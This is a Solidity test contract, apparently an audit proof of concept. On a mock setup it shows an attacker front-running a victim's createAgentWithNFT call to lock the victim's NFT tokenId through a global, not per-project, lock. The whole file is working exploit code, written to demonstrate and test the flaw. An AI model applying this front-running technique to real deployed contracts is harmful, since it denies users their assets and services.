// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes4 sel = bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

        // Legitimate operation before attack: victim creates agent with tokenId 1
        bytes memory beforeData = abi.encodeWithSelector(
            sel, keccak256("victimProjBefore"), "proposal", address(0), "server", uint256(1)
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgentWithNFT", address(blueprint), beforeData);
        assertTrue(okBefore, "legit before failed");

        // Attacker front-runs the victim's pending createAgentWithNFT for tokenId 2,
        // using their own projectId (L01: tokenId lock is global, not per-project).
        bytes memory attackData = abi.encodeWithSelector(
            sel, keccak256("attackerProj"), "proposal", address(0), "server", uint256(2)
        );
        vm.prank(attacker);
        (bool attackOk,) = address(blueprint).call(attackData);

        // Fresh legitimate operation of the same kind after the attack: victim uses tokenId 2
        bytes memory afterData = abi.encodeWithSelector(
            sel, keccak256("victimProjAfter"), "proposal", address(0), "server", uint256(2)
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgentWithNFT", address(blueprint), afterData);

        assertTrue(attackOk, "attacker could not consume victim tokenId");
        assertFalse(okAfter, "victim still able to create agent with tokenId");
    }
}

